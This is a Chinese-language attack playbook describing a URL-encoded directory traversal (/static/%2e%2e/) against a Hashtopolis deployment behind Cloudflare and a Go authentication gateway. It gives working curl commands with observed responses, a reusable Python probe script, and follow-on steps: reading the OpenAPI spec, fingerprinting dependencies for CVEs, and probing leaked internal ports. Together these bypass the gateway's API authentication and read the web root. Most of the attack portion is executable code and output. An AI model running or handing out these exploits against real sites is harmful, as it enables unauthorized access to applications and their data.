# Apache /static/%2e%2e/ 单层编码目录穿越 → 读 Web 根 + 绕过网关 /api/* 鉴权

## 结论一句话
`/static/%2e%2e/<file>` 由 Cloudflare 原样放行、Apache 解码 `%2e%2e` 后上跳一级到 Web 根，
形成**未鉴权目录穿越 + 网关鉴权绕过**：网关只拦字面 `/api/` 前缀，路径以 `/static/` 开头即放行，
Apache 解码后把请求交给 Web 根下真实的 `/api/*.php` 执行。

实测环境：Hashtopolis v1.0.1（OpenAPI version=v1.0.1）+ Apache + Cloudflare + 自研 Go 认证网关。
后端 Apache 实际监听 `127.0.0.1:8081`（由 301 Location 泄露）。

## 前置条件
- HTTPS 可达；**零凭据 / 零 Cookie / 零 Token**。
- 站点存在交还给 Apache 的静态前缀（`/static/`、`/assets/`、`/uploads/`），且其目录与 Web 根同级。
- 客户端不得归一化路径（curl `--path-as-is`，或 python `http.client` 直接写原始 path）。
- 本机有 TUN/fake-IP/全局代理：curl 加 `--noproxy '*'`，requests 用 `trust_env=False`，证书异常加 `-k`。

## 一、最小验证（4 发，每发都有硬判据）

```bash
HOST=hapi.example.com

# 1) 阴性对照：/static/ 里没有这个文件
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://$HOST/static/zzz.css"
# 实测 -> 404 236

# 2) 正控：跳出 /static/，且 PHP 真实执行（应用自己的报错正文，不是静态 404 页）
curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
  "https://$HOST/static/%2e%2e/getFile.php"
# 实测 -> 200 18  "ERR1 - no file set"
# 对照：GET /getFile.php 同样 200 18B（同构）

# 3) 读 Web 根首页
curl -sk --noproxy '*' -o idx.html -w '%{http_code} %{size_download}\n' \
  "https://$HOST/static/%2e%2e/index.php"
# 实测 -> 200 7471  Hashtopolis 登录页（含 <title>Hashtopolis）

# 4) 网关鉴权绕过（本打法核心）
curl -sk --noproxy '*' -o /dev/null -w 'direct: %{http_code}\n'   "https://$HOST/api/user.php"
curl -sk --noproxy '*' -o /dev/null -w 'viaTrav:%{http_code}\n'  "https://$HOST/static/%2e%2e/api/user.php"
# 实测 direct: 401 {"error":"未登录或登录已过期"}
#      viaTrav: 200 {"section":"INV","request":"INV","response":"ERROR","message":"Invalid user api query!"}
```

## 二、加码：拉 OpenAPI 与内网地址

```bash
# 完整 OpenAPI（据此推 legacy v1 API 语义，无需登录）
curl -sk --noproxy '*' -o openapi.json -w '%{http_code} %{size_download}\n' \
  "https://$HOST/static/%2e%2e/api/server_openapi.php"
# 实测 -> 200 56147  version=v1.0.1

# 内网监听地址泄露（301 不跟随后看 Location）
curl -sk --noproxy '*' -D - -o /dev/null "https://$HOST/static/%2e%2e/api"
# 实测 -> HTTP/1.1 301
#          Location: http://127.0.0.1:8081/api/
#          Content-Length: 274
```

## 三、可直接改 HOST 复用的脚本（python3，零依赖）

```python
#!/usr/bin/env python3
# usage: python probe_static_traversal.py hapi.example.com
import http.client, ssl, sys, json

HOST = sys.argv[1]
CTX = ssl._create_unverified_context()

def req(path, host=None):
    c = http.client.HTTPSConnection(host or HOST, 443, timeout=20, context=CTX)
    c.request("GET", path, headers={"Host": host or HOST,
                                    "User-Agent": "Mozilla/5.0",
                                    "Connection": "close"})
    r = c.getresponse()
    body = r.read()
    hdrs = dict(r.getheaders())
    c.close()
    return r.status, hdrs, body

checks = [
    ("neg  /static/zzz.css",            "/static/zzz.css"),
    ("pos  /static/%2e%2e/getFile.php", "/static/%2e%2e/getFile.php"),
    ("root /static/%2e%2e/index.php",   "/static/%2e%2e/index.php"),
    ("api  /api/user.php (direct)",     "/api/user.php"),
    ("byp  /static/%2e%2e/api/user.php","/static/%2e%2e/api/user.php"),
    ("leak /static/%2e%2e/api",         "/static/%2e%2e/api"),
]
for name, p in checks:
    try:
        st, h, b = req(p)
        print(f"{name:36s} {st} {len(b)}B loc={h.get('Location','')!r} head={b[:60]!r}")
    except Exception as e:
        print(f"{name:36s} ERR {e}")

# 判据：
#  neg  404 且与 pos 不同大小
#  pos  200 且正文是应用自己吐的字符串
#  byp  200 而 api direct 401  -> 网关鉴权被绕过
#  leak 301 + Location 含 127.0.0.1:<port>
```

## 四、边界与失败原因（先读这段再决定要不要继续）
- **深度上限 = Web 根一级**：相邻双 `../`（`%2e%2e/%2e%2e/`、`%2e%2e%2f%2e%2e%2f`）在本例全部被
  Cloudflare 统一 400 / 155B（CF-RAY 空）。不要在多层穿越上重复花包。
- Web 根内通常**没有** `.env` / 配置副本：本例 130 个候选文件名全 404，`/inc/` 是 Apache 真实路径
  直接 403。所以本漏洞的产出是「应用源码可读 + API 免鉴权」，不是「配置口令」。
- 判 200 必须做同构比对：SPA / 自定义错误页会给 200；只有 size 与正文结构跟直连 URL 一致才算。
- 若网关按**解码后**路径匹配 `/api` 前缀，第 4 发仍 401 —— 此时只有文件读取，没有鉴权绕过。
- 若 `%2e%2e` 被后端（nginx alias 归一化、Tomcat 归一化）提前消解，正控会与阴性对照同大小（同 404），
  换编码变体各测一次再收工。

## 五、从文件读取往上的思路（本例未取得，记录以便复用）
1. `server_openapi.php` → 全量 legacy v1 API 定义 → 逐条打未鉴权接口（本例 `/api/user.php` 已可直接执行）。
2. 读 `composer.json` / `composer.lock` → 精确依赖版本指纹 → 比对已知 CVE。
3. 读 `api/*.php` 源码（若 Apache 不解析而回源）或找 `install/`、`inc/` 配置目录。
4. 301 泄露的 `127.0.0.1:<port>` 用于判断源站架构；若有 SSRF/直连面可尝试打内网端口。